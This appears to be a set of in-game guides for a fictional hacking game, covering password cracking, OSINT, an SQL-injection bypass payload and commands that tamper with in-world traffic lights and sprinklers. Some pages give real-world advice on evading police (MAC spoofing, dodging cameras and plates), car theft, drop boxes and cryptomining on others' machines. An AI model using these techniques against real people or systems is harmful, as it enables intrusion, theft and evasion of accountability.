sudo apt install -y john hashcat wordlists
echo -n "sunshine" | md5sum | cut -d" " -f1 > hash.txt
john --format=raw-md5 --wordlist=/usr/share/wordlists/passwords.txt hash.txt
```

`hashcat` does the same on the graphics card, which is a great deal faster.

```sh
hashcat -m 0 hash.txt /usr/share/wordlists/passwords.txt
```

| -m | What it is |
|---|---|
| 0 | MD5 |
| 100 | SHA1 |
| 1400 | SHA256 |
| 7400 | Linux passwords, from `/etc/shadow` |
| 22000 | A Wi-Fi handshake |

No list has it? Try every combination of a shape: `-a 3` and then `?l` for a letter, `?u` a capital, `?d` a digit. `Rovers` and four digits is ten thousand tries, which is nothing.

## Choosing a good one

Length beats cleverness. Four ordinary words that do not belong together, and a different set for every place. People reuse passwords, which is why one leaked bakery can open a bank.

=== recon | Breaking in, with permission | Finding out about people
You would be amazed what people will tell you if you simply read it.

## Perch

Everybody posts there. Their dog, their team, their first day at work with the badge held up to the camera.

```sh
curl -s "https://perch.qtr/find?q=payroll" | grep -o '/u/[a-z0-9_.]*' | sort -u
```

Then read the whole of their page. You are looking for the answers to **secret questions**: first pet, mother's maiden name, the street they grew up in.

## Photographs

A photo from a phone remembers more than the picture.

```sh
sudo apt install -y libimage-exiftool-perl
exiftool ~/Pictures/*
```

The time, the phone, and often the exact place. Look at the one that came with your laptop. Read the last line twice. `exiftool -all= photo.jpg` takes it all out again. Do that to yours before you post them.

## Lantern

The search engine at [lantern.qtr](https://lantern.qtr/) reads everything companies put up, including things they did not mean to.

## Talking

People in the street will chat. Somebody carrying a box gets doors held open. Sit near an office at lunchtime and listen. Never underestimate a bin: they hold drafts, receipts and sticky notes, and nobody has ever put a password on one.

> A company can patch a server in an afternoon. It cannot patch Halima from payroll, who is kind, busy, and has a cat called Pudding.

=== bounty | Breaking in, with permission | Writing a report that gets paid
[Fairplay](https://fairplay.qtr/) is where companies say, in writing, "you may look at this". Read the page for the company first. It says exactly which address you may test. The one next to it may not be included.

## The rules, in practice

- Find **one** proof and stop. Each company has a line starting `FP-` somewhere it should not be readable. That line is your proof.
- Do not change anything. Do not take a copy home.
- Do not tell Perch.

## The report

There are two boxes. Paste the `FP-` line into the first. In the second, say how, so that somebody tired can follow it:

```
On order.proof.qtr/login, put  admin' --  in the username box
(with a space at the end) and anything as the password.
You are logged in as admin. The name goes straight into the
SQL query. Use placeholders instead.
```

A thin explanation gets thirty per cent less. They usually answer within the hour.

## Then what

Some of them will put a job on gigwell to have it mended. You already know where the hole is. See [Fixing a website](guide:fix).

=== fix | Breaking in, with permission | Fixing a website
Take a **Website** job from gigwell. They give you a login for their server.

```sh skip
ssh fixer@order.proof.qtr
```

Find what runs there, then find its code:

```sh skip
systemctl list-units --type=service
systemctl cat proof
```

`ExecStart` in that answer says which file it runs. Open it with `nano`, and make a copy first. Always make a copy first.

```sh skip
cp app.py app.py.before
nano app.py
```

## The usual three

**Text glued into SQL.** Swap the glue for question marks.

```py
r = db().execute("SELECT * FROM users WHERE name = ? AND pass = ?", (u, p)).fetchone()
```

**Text glued into a command.** Use a list, and check what you were given.

```py
import re, subprocess
if not re.fullmatch(r"[0-9a-z.\-]{1,60}", host):
    abort(400)
out = subprocess.run(["ping", "-c", "1", host], capture_output=True, text=True).stdout
```

**Nobody asked whose it is.** Compare, and refuse.

```py
if session.get("member") != i:
    abort(403)
```

## Then start it again

```sh skip
sudo systemctl restart proof
systemctl status proof
journalctl -u proof | tail
```

They check two things before they pay: that the old trick has stopped working, and that ordinary customers can still get in. Test both yourself.

=== board | The other side | The other board
**None of this is legal.** It is a game, and it is still worth saying.

The board is called nightjar. You reach it through [Tor](guide:tor), and it pays in **Quarks**, straight to the wallet you give it.

```sh tor
curl -s --socks5-hostname 127.0.0.1:9050 http://nightjar4vtx2qml.onion/ | grep -c "<"
```

It is nicer in the browser. Once Tor is running, type the address in and go.

## How it works

Somebody wants a thing to be true: a screen that says something, a parcel that goes somewhere else, a street with no lights. You make it true. nightjar looks, sees that it is true, and pays. Nobody asks how you did it, and nobody will come and get you.

- Cheap ones first. They get harder and they pay more when you have done a few.
- Read all of it. The people who write these cannot help giving hints.
- Some want a file or a name. Paste it into the box.
- One wants something carried to the docks. In person. At night.

## Before you start

Read [Not getting caught](guide:opsec). Then read it again. The jobs are not the hard part.

=== tor | The other side | Tor, and addresses that end in .onion
Your request is wrapped three times and passed along three volunteers. The first knows who you are. The last knows where you are going. None of them knows both.

```sh
sudo apt install -y tor torsocks
sudo systemctl start tor
systemctl status tor | head -3
```

It listens on port 9050 of your own computer. Send things through it:

```sh tor
curl -s --socks5-hostname 127.0.0.1:9050 https://lantern.qtr/ip
torsocks curl -s https://lantern.qtr/ip
```

Neither of those is you. While Tor is running, the browser opens `.onion` addresses as well: those are services that hide where they are, too.

## What it does not do

- It does not make you a different person. If you log in as yourself, you are yourself.
- The last computer on the path can read anything that is not encrypted.
- Everyone on your network can see that you **use** Tor, only not for what.
- Sites can see that you came from Tor. Some turn you away.

You can run a hidden service of your own. See [Your own server](guide:server).

=== vpn | The other side | VPNs, and which ones tell
A VPN takes everything you send, wraps it up and lets it out somewhere else. The café sees only that you talk to the VPN. The website sees the VPN's address instead of yours.

The VPN sees everything. You have moved the problem to somebody you hope is on your side.

| | Hush | Hollow |
|---|---|---|
| Price | £29, for ever | £60, once |
| Says | "Go completely invisible*" | "We keep nothing" |
| When the police write to them | read the asterisk | they get a drawing of an empty drawer |

## Setting one up

Buy a ticket on their site. The code comes by mail. Then make a pair of keys:

```sh
sudo apt install -y wireguard
wg genkey | tee vpn.key | wg pubkey
```

What it shows is the public half. Paste that and your ticket code into the form on the VPN's page. It gives you a small file to save as `/etc/wireguard/hollow.conf`, with your own private key (`cat vpn.key`) in the first gap.

```sh skip
sudo wg-quick up hollow
sudo wg
curl -s https://lantern.qtr/ip
sudo wg-quick down hollow
```

The **Network** app has a switch for it as well.

## Common mistakes

- Paying for it with your own card. There is a cash machine and there are Quarks.
- Forgetting to switch it on. Check the address **before**, not after.
- Being invisible to the website, and logging in with your own name.

=== opsec | The other side | Not getting caught
Nobody is ever caught by one thing. They are caught by four small ones that point the same way. Here is what gets written down, and where.

## On the computer you visited

Web servers keep a line for every request: address, time, page. SSH keeps one for every login. If you have root there:

```sh
sudo tail -3 /var/log/auth.log
```

They are only files. But an empty log looks odd, a log with one hour missing looks odder, and police and banks keep a second copy somewhere else.

## On the network you used

- Your home router gives your home address. **Never from home.**
- Networks remember your card's hardware address. It can be changed:

```sh
sudo apt install -y macchanger
sudo macchanger -r wlan0
```

- A café's Wi-Fi is anonymous. The camera above the till is not.

## On the street

- Council cameras film most junctions. All of them record to one machine.
- Put your **hood** up before you do it, not during.
- Number plates are read. Your own car outside a burgled building is a signed confession.
- Your phone tells the network which mast it is near. You can switch it off, or leave it at home.
- A card payment nearby puts you nearby.

## In your head

Do not go back to look. Do not use the same name twice. Do not tell anyone, and especially do not tell Perch.

## When it goes wrong anyway

Read [What the police actually do](guide:police). It is less exciting than you hope, and more thorough.

=== police | The other side | What the police actually do
## Straight away

If somebody sees you do it, they ring. The lamps at the top of your screen are how badly you are wanted. One is an officer strolling over. Five is everybody.

They search a circle round the last place anyone **saw** you, blue on the map. Get out of it without being seen. Change direction, change cars, put a hood on, go indoors. If they lose you for long enough they stop, for today.

If an officer is within reach and you stop moving, that is an arrest. You get one chance to twist free. **If they take you, it is game over**: you go back to a morning, or to the last time you came home, and everything since then has not happened.

## Afterwards

Somebody opens a case. A detective works through it, a little every day:

- asks the owner of the computer for its **logs**
- asks the internet company who had that **address**
- pulls the **camera** recordings, if nobody stopped them
- asks the bank about **card payments**, and the phone company about **masts**
- checks **number plates**
- talks to anybody who saw you

Each thing they find makes them more sure. Somewhere past half they will ring and ask you to come in. Near the top there is a warrant, and they come to your home, early, and take your computers with them.

They can only find what is still there. That is the whole game.

## If they come to your door

You get a moment. There is a back window and a drainpipe. There is also lying on the floor and not breathing, which works about half the time, and only puts it off.

## Walking in by yourself

You can settle it before they catch you. Go to the desk on the High Street and hand yourself in:

- **A solicitor** costs money and makes things shorter.
- **Talking** makes this one shorter, and gives them the next one.
- **Saying nothing** costs what it costs.

You pay, you may spend a night or two, and it is over. The things they took from you are in the evidence room. It is a real room.

## Their computers

They have a case system, called CAD, on their own network. It is copied to a second machine at three every morning, so anything you change in one is put right by the other unless you change both. The front desk is always open, and the back door has a lock on it that was chosen by the lowest bidder.

=== locks | The other side | Doors, cars and other locks
## Doors that are shut

**E** on a door out of hours gives you a choice. A set of picks opens most of them. Stop the needle in the bright part, as many times as there are pins. Breaking the glass is faster and everybody hears.

Some doors have a **keypad**. Every door that Keystone looks after has its code in one spreadsheet on the front-desk computer.

Inside, you have until somebody comes. If there is an alarm, there is a box, and the box wants a code.

## Cars

| | How |
|---|---|
| Old ones, like the Mallard | A coat hanger and some patience |
| Ordinary ones | Try the handle. Really |
| Electric and new | A key relay, or the owner's phone |

Then there are two wires under the steering column that want to meet. The owner reports it by lunchtime, and after that every camera in the city is looking for the plate. Hob will paint a car without asking why, and does plates if you ask nicely. Barnaby's takes cars that need to stop existing.

## Pockets

Walk behind somebody, crouch, and wait until they are thinking about something else. A badge can be read through a coat if you have the tool for it.

## Machines on corners

Grey cabinets at big junctions are traffic lights. Green ones are Quarter Fibre. Substations have both a fence and an opinion. Plug the laptop in and you are on their network, **on the inside**.

=== streets | The other side | The streets are computers
Everything here is illegal and most of it is noticed. It is also why you came.

## Traffic lights

The Guildhall runs them from a machine only its own network can reach: `10.40.2.10`. Get onto that network through a junction cabinet, or through [the helpful little box](guide:cmdi). The engineers' little program is public, and so is its history. See [Git](guide:git).

```sh skip
curl -s http://10.40.2.10/junctions
curl -s -H "X-Key: the-key-you-found" -d id=14 -d mode=all-red http://10.40.2.10/set
```

The modes are `auto`, `green-ns`, `green-ew`, `all-red` and `flash-amber`. Look out of the window afterwards.

## Cameras

Every council camera records to one machine, two doors along from the traffic lights. Its login has never been changed. If you stop a camera, it is not recording you, and somebody may notice that it is not recording anything.

Private cameras are on the shop's own Wi-Fi. They still have the maker's password on them more often than not.

## Street lamps

Harbour Grid switches them from an old box behind the substation fence. There is an engineers' login. Things you do look different in the dark, and so do you.

## Screens, trains and music

The big screens belong to Brightside, the departures board belongs to the railway and the jukebox belongs to the pub. Each of them is a small web page that somebody assumed nobody would find.

```sh
curl -s "https://lantern.qtr/?q=billboard" | grep -o "https*://[a-z./]*brightside[a-z./]*" | sort -u
```

## Parcels

Northgate's drivers type where a parcel is going into a page. Parcels believe that page completely.

=== crumbs | The other side | Leaving a crumb
A **crumb** is a computer the size of a biscuit. Plugged into somebody's network it is on the inside, day and night, and it rings you, so their firewall never minds.

Volt sells them as hobby computers. You need to be in the building for ten seconds: a socket in a meeting room, behind a television, in a cabinet on the corner.

Afterwards it has a name, and you can reach it from anywhere:

```sh skip
ssh {user}@crumb1.dyn.qtr
ip a
nmap -sn 10.16.0.0/24
```

What you type there comes out **there**. To them it looks like the call is coming from inside the house.

- It is a thing with your fingerprints on it. Somebody will find it one day.
- Offices with a security person look at who joins the **Wi-Fi**. Fewer of them look at sockets.
- Pick them up again when you have finished. The map shows where you left them.

The cheap version is a USB stick with "wages" written on it, left in a car park. You cannot choose who picks it up. Somebody always does.

=== country | The other side | The country is computers too
Out past the last bus stop, nobody has an IT department. They have a cousin. Fourteen places out there run on a small computer, and each one does something you can see from a hill.

There are two sorts. Some have a website, and you can get at those from bed. The rest are only on their own Wi-Fi, so you have to go and stand there, which is the point of having legs.

## The ones with a website

Start by looking. Every one of these gives something away for nothing.

```sh
curl -s https://halcyon.qtr/robots.txt
curl -s https://halcyon.qtr/api/irrigation
```

`robots.txt` is a polite list of places a site would rather you did not look. The golf club has put its sprinklers on that list. Turning one on is a single request, and nothing asks who you are:

```sh skip
curl -s -X POST "https://halcyon.qtr/api/irrigation/6?on=1"
```

The others, and what to try first:

- `starlight.qtr`, the drive-in. Its posters are files, and it does not check which file you ask for. See [asking for the wrong file](guide:paths).
- `longfield.qtr`, the festival. The crew login builds its question to the database out of whatever you type. See [SQL injection](guide:sqli).
- `marramgrand.qtr`, the hotel. The booking search has the same trouble, and there is a staff list behind it.
- `apex.qtr`, the karts. The lap board takes any time you send it, and the pit wall believes a cookie. See [how the web talks](guide:http).
- `scour.qtr`, the quarry. Somebody published the folder that remembers every change. See [Git](guide:git).
- `signs.roads.qtr`, the road signs. The password is the one on the sticker. Traffic does what the signs say.

## The ones you have to visit

Go there, open the laptop, and see what is in the air.

```sh skip
nmcli dev wifi list
nmcli dev wifi connect GannetHead password the-password
```

These people name their Wi-Fi after the place and take the password from the nearest plaque: a founding date, a height, a favourite word on a sticky note. Read the walls. Look through the windows. A network shown as `--` is hidden, so you need its name as well, and somebody always writes that down too.

Once you are on, `ip a` tells you which network you are in. The computer is nearly always at `.10`.

- The lighthouse can turn, stand still, or say something in Morse.
- The mast on Tern Needle feeds every car radio in the county.
- The scoreboard at the Kiln shows whatever it is told.
- The dam does exactly what it is told. Somebody lives downstream.
- The Palm House decides when it is night. One plant is waiting for that.
- The arcade knows how hard the claw grips.
- The solar farm pays somebody for the sun, by account number.

## What gets noticed

A lamp that has stopped is noticed in a few hours, by boats. A changed account number is noticed at the end of the week, by an accountant, and that is worse. Put things back when you have finished. Nobody investigates a scoreboard that is right.

=== bank | The other side | The bank, slowly
Read this one twice. Nothing else in the city is watched as closely.

**The website** is good. The person who made it knew what they were doing, and there is no point standing at the front door.

**The branch** is a room full of people being polite. The staff Wi-Fi password went out in a training handout, and handouts go in the bin. The tills talk to the ledger through a small program.

**The ledger** is a computer called core, which only talks to its own network. It keeps every account, and every movement between accounts.

## Why it is hard

At two every morning the bank adds everything up. A balance that changed without a payment to explain it is put back, and somebody is told. So it is no use writing a bigger number next to your name. Money has to **move**: out of one account, into another, with a reference, like money does.

Large sums into an ordinary person's account are looked at by a human being called Victor, who enjoys it.

## Whose money

There is an account in there that belongs to a company with a boat. The boat does not exist. If you find out whose it is, you may decide this is the only burglary in the city that would improve it.

=== server | Running things | Your own server
A computer of your own that never sleeps, with its own address. [Tern](https://tern.qtr/) rents them by the week.

Pick a plan, give it a name and pay. A minute later:

```sh skip
ssh root@yourname.ternbox.qtr
```

The password comes by mail. Change it with `passwd` while you are in there, and then [use a key](guide:ssh). Strangers start guessing at new servers within the hour.

## Put a page on it

```sh vps
sudo apt install -y nginx
echo "<h1>Hello from {user}</h1>" | sudo tee /var/www/html/index.html
sudo systemctl enable --now nginx
curl -s http://localhost/
```

Now open `http://yourname.ternbox.qtr` in the browser at home.

## Something that thinks

```sh vps
cat > app.py <<'EOF'
from flask import Flask, request
app = Flask(__name__)

@app.route('/')
def home():
    who = request.args.get('name', 'stranger')
    return 'Hello, ' + who + '. You came from ' + request.remote_addr

app.run(host='0.0.0.0', port=8000)
EOF
sudo apt install -y python3-flask
nohup python3 app.py > app.log 2>&1 &
sleep 1
curl -s "http://localhost:8000/?name=Ada"
```

(That greeting repeats whatever it is given. What would happen if somebody's name was `<script>`? Use `escape` from flask, or a template.)

## A hidden one

With Tor on the server, a site can have an address that nobody can trace to a building.

```sh vps
sudo apt install -y tor
printf 'HiddenServiceDir /var/lib/tor/site\nHiddenServicePort 80 127.0.0.1:80\n' | sudo tee -a /etc/tor/torrc
sudo systemctl restart tor
sudo cat /var/lib/tor/site/hostname
```

## Using it as a middleman

Anything you run on the server comes from the server's address. Your name is on the bill, though. The police can read a bill.

=== harden | Running things | Locking down your own computer
Other people read these guides as well.

## Close what you do not use

```sh
ss -tln
sudo ufw enable
sudo ufw status
```

`ufw enable` refuses everybody from outside unless you say otherwise. If you want SSH from elsewhere, `sudo ufw allow 22`.

## Keep it up to date

```sh
sudo apt update
sudo apt upgrade -y
```

## Stop the guessing

On a server, set up a [key](guide:ssh) first, check that it works, and then turn passwords off:

```sh vps
sudo sed -i 's/^#*PasswordAuthentication.*/PasswordAuthentication no/' /etc/ssh/sshd_config
sudo systemctl restart ssh
sudo apt install -y fail2ban
```

`fail2ban` shuts the door on any address that gets it wrong too often.

## Encrypt the disk

In **Settings**, under Privacy. If somebody takes the laptop, what they have is a paperweight. The police take laptops.

## Look at who has been here

```sh
last
sudo grep "Failed password" /var/log/auth.log | tail -3
```

=== backup | Running things | Backups, before you need one
Three copies, two kinds of place, one of them somewhere else. That is the whole of it.

```sh
tar czf docs.tar.gz Documents
tar tzf docs.tar.gz
```

`c` makes one, `t` looks inside, `x` takes it out again. Send it to your server:

```sh skip
scp docs.tar.gz root@yourname.ternbox.qtr:
```

And lock it first, if it matters:

```sh
openssl enc -aes-256-cbc -pbkdf2 -in docs.tar.gz -out docs.enc -pass pass:four-odd-words-here
rm docs.tar.gz
openssl enc -d -aes-256-cbc -pbkdf2 -in docs.enc -out back.tar.gz -pass pass:four-odd-words-here
tar tzf back.tar.gz
```

A backup you have never opened is a hope.

=== crypto | Running things | Keeping a secret
## Hashes: did it change?

```sh
echo "pay 10" | sha256sum
echo "pay 11" | sha256sum
```

One letter different, and nothing about the answer is the same. You cannot go backwards. That is why computers keep hashes of passwords, and why sites print them next to downloads.

## One key: for yourself

`openssl enc`, as in [Backups](guide:backup). Whoever knows the word can open it.

## Two keys: for somebody else

You give everyone your **public** key. Anything locked with it opens only with your **private** one, which you give to nobody. So people can write to you without having met you.

```sh
gpg --quick-generate-key {user}
gpg -k
echo "meet me under the clock" > note.txt
gpg -e -r {user} note.txt
ls note.txt*
```

The `.gpg` one is safe to send by carrier pigeon.

```sh
gpg -d note.txt.gpg
```

## Hidden in plain sight

A picture can carry a file, and it still looks like a picture.

```sh
sudo apt install -y steghide
steghide info ~/Pictures/gerald-birthday.jpg
```

When it says there is something in there, `steghide extract -sf` and the name of the picture gets it out. It will ask for a word.

If somebody goes to the trouble of posting a very dull photograph, look inside it.

=== quark | Running things | Quarks
A Quark is money that is only an entry in a list, and everybody has the list. The price is on [quark.qtr](https://quark.qtr/) and it never sits still.

```sh
curl -s https://quark.qtr/api/price
```

## Wallets

Your wallet is twelve words. Whoever knows the twelve words has the money, and there is no telephone number to ring. Write them on paper. Then look at where other people have written theirs.

[Pouch](https://pouch.qtr/) will look after a wallet for you, which is convenient, and means somebody else has your twelve words.

## It is not anonymous

Every payment is public for ever. What is missing is the name. The moment you sell Quarks for pounds into your own bank account, there is a name.

## Mining

Your graphics card guesses numbers, and now and then it wins a crumb.

```sh skip
sudo apt install -y miner
qminer -o pool.quark.qtr:3333 -u YOUR-WALLET
```

It is warm, it is loud, and the electricity goes on your bill. People who mine on computers that are not theirs do very well out of it, until somebody runs `ps aux`.
